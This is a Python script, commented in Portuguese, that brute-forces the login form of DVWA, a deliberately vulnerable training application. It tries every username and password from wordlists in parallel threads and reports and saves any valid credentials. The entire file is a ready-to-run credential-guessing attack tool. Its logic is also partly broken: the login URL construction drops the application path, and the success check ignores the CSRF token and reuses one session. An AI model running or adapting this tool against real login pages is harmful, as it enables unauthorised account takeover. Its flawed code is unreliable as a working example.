#!/usr/bin/env python3

################################################################################
# Script: Teste de Força Bruta em DVWA
# Descrição: Automatiza o ataque de força bruta contra o formulário de login
#            do DVWA (Damn Vulnerable Web Application)
# Uso: python3 brute_force_dvwa.py <target_url> [--threads N]
# Exemplo: python3 brute_force_dvwa.py http://192.168.56.102/dvwa/ --threads 4
################################################################################

import requests
import sys
import argparse
import time
from datetime import datetime
from urllib.parse import urljoin
from concurrent.futures import ThreadPoolExecutor, as_completed
import warnings

# Suprimir avisos de SSL
warnings.filterwarnings('ignore', message='Unverified HTTPS request')

class DVWABruteForceTester:
    """Classe para testar força bruta no DVWA"""
    
    def __init__(self, target_url, usernames_file, passwords_file, threads=4):
        """
        Inicializa o testador
        
        Args:
            target_url: URL base do DVWA (ex: http://192.168.56.102/dvwa/)
            usernames_file: Arquivo com lista de usuários
            passwords_file: Arquivo com lista de senhas
            threads: Número de threads paralelas
        """
        self.target_url = target_url.rstrip('/')
        self.login_url = urljoin(self.target_url, '/login.php')
        self.usernames_file = usernames_file
        self.passwords_file = passwords_file
        self.threads = threads
        self.session = requests.Session()
        self.session.verify = False
        self.found_credentials = []
        self.attempts = 0
        self.start_time = None
        
    def load_wordlists(self):
        """Carrega as wordlists de usuários e senhas"""
        try:
            with open(self.usernames_file, 'r') as f:
                self.usernames = [line.strip() for line in f if line.strip()]
            
            with open(self.passwords_file, 'r') as f:
                self.passwords = [line.strip() for line in f if line.strip()]
            
            print(f"[*] Carregadas {len(self.usernames)} usuários")
            print(f"[*] Carregadas {len(self.passwords)} senhas")
            print(f"[*] Total de combinações: {len(self.usernames) * len(self.passwords)}")
            
            return True
        except FileNotFoundError as e:
            print(f"[!] Erro ao carregar wordlists: {e}")
            return False
    
    def test_credentials(self, username, password):
        """
        Testa um par de credenciais contra o DVWA
        
        Args:
            username: Nome de usuário
            password: Senha
            
        Returns:
            Tupla (username, password, sucesso)
        """
        try:
            # Dados do formulário
            data = {
                'username': username,
                'password': password,
                'Login': 'Login'
            }
            
            # Fazer requisição POST
            response = self.session.post(
                self.login_url,
                data=data,
                timeout=5,
                allow_redirects=True
            )
            
            # Verificar se o login foi bem-sucedido
            # DVWA redireciona para index.php em caso de sucesso
            if 'index.php' in response.url or 'Welcome' in response.text or 'logout' in response.text.lower():
                return (username, password, True)
            else:
                return (username, password, False)
                
        except requests.exceptions.RequestException as e:
            print(f"[!] Erro ao testar {username}:{password} - {e}")
            return (username, password, False)
    
    def run_brute_force(self):
        """Executa o ataque de força bruta"""
        self.start_time = datetime.now()
        
        print(f"\n[*] Iniciando ataque de força bruta...")
        print(f"[*] Timestamp: {self.start_time}")
        print(f"[*] Threads: {self.threads}\n")
        
        # Usar ThreadPoolExecutor para paralelizar
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            
            # Submeter todas as combinações
            for username in self.usernames:
                for password in self.passwords:
                    future = executor.submit(self.test_credentials, username, password)
                    futures.append(future)
            
            # Processar resultados conforme completam
            for future in as_completed(futures):
                username, password, success = future.result()
                self.attempts += 1
                
                if success:
                    print(f"[+] CREDENCIAL ENCONTRADA: {username}:{password}")
                    self.found_credentials.append((username, password))
                
                # Exibir progresso a cada 10 tentativas
                if self.attempts % 10 == 0:
                    elapsed = (datetime.now() - self.start_time).total_seconds()
                    rate = self.attempts / elapsed if elapsed > 0 else 0
                    print(f"[*] Progresso: {self.attempts}/{len(self.usernames) * len(self.passwords)} "
                          f"({rate:.1f} tentativas/s)")
    
    def print_results(self):
        """Exibe os resultados do teste"""
        elapsed = (datetime.now() - self.start_time).total_seconds()
        
        print(f"\n{'='*60}")
        print(f"RESULTADOS DO TESTE DE FORÇA BRUTA - DVWA")
        print(f"{'='*60}")
        print(f"[*] Alvo: {self.target_url}")
        print(f"[*] Tentativas: {self.attempts}")
        print(f"[*] Tempo decorrido: {elapsed:.2f} segundos")
        print(f"[*] Taxa média: {self.attempts/elapsed:.2f} tentativas/s")
        print(f"[*] Credenciais encontradas: {len(self.found_credentials)}")
        
        if self.found_credentials:
            print(f"\n[+] CREDENCIAIS VÁLIDAS:")
            for username, password in self.found_credentials:
                print(f"    - {username}:{password}")
        else:
            print(f"\n[*] Nenhuma credencial válida encontrada")
        
        print(f"{'='*60}\n")
    
    def save_results(self, output_file):
        """Salva os resultados em um arquivo"""
        try:
            with open(output_file, 'w') as f:
                f.write(f"RESULTADOS DO TESTE DE FORÇA BRUTA - DVWA\n")
                f.write(f"{'='*60}\n")
                f.write(f"Alvo: {self.target_url}\n")
                f.write(f"Data/Hora: {self.start_time}\n")
                f.write(f"Tentativas: {self.attempts}\n")
                f.write(f"Credenciais encontradas: {len(self.found_credentials)}\n")
                f.write(f"{'='*60}\n\n")
                
                if self.found_credentials:
                    f.write("CREDENCIAIS VÁLIDAS:\n")
                    for username, password in self.found_credentials:
                        f.write(f"  {username}:{password}\n")
                else:
                    f.write("Nenhuma credencial válida encontrada\n")
            
            print(f"[*] Resultados salvos em: {output_file}")
        except Exception as e:
            print(f"[!] Erro ao salvar resultados: {e}")

def main():
    """Função principal"""
    parser = argparse.ArgumentParser(
        description='Teste de força bruta no DVWA',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Exemplos:
  python3 brute_force_dvwa.py http://192.168.56.102/dvwa/
  python3 brute_force_dvwa.py http://192.168.56.102/dvwa/ --threads 8
  python3 brute_force_dvwa.py http://192.168.56.102/dvwa/ -u custom_users.txt -p custom_pass.txt
        '''
    )
    
    parser.add_argument('target_url', help='URL base do DVWA (ex: http://192.168.56.102/dvwa/)')
    parser.add_argument('-u', '--usernames', default='wordlists/usernames.txt',
                        help='Arquivo com lista de usuários (padrão: wordlists/usernames.txt)')
    parser.add_argument('-p', '--passwords', default='wordlists/passwords.txt',
                        help='Arquivo com lista de senhas (padrão: wordlists/passwords.txt)')
    parser.add_argument('-t', '--threads', type=int, default=4,
                        help='Número de threads paralelas (padrão: 4)')
    parser.add_argument('-o', '--output', default=None,
                        help='Arquivo para salvar resultados')
    
    args = parser.parse_args()
    
    # Validar URL
    if not args.target_url.startswith(('http://', 'https://')):
        print("[!] URL deve começar com http:// ou https://")
        sys.exit(1)
    
    # Criar testador
    tester = DVWABruteForceTester(
        args.target_url,
        args.usernames,
        args.passwords,
        args.threads
    )
    
    # Carregar wordlists
    if not tester.load_wordlists():
        sys.exit(1)
    
    # Executar teste
    try:
        tester.run_brute_force()
    except KeyboardInterrupt:
        print("\n[!] Teste interrompido pelo usuário")
    
    # Exibir e salvar resultados
    tester.print_results()
    
    if args.output:
        tester.save_results(args.output)

if __name__ == '__main__':
    main()
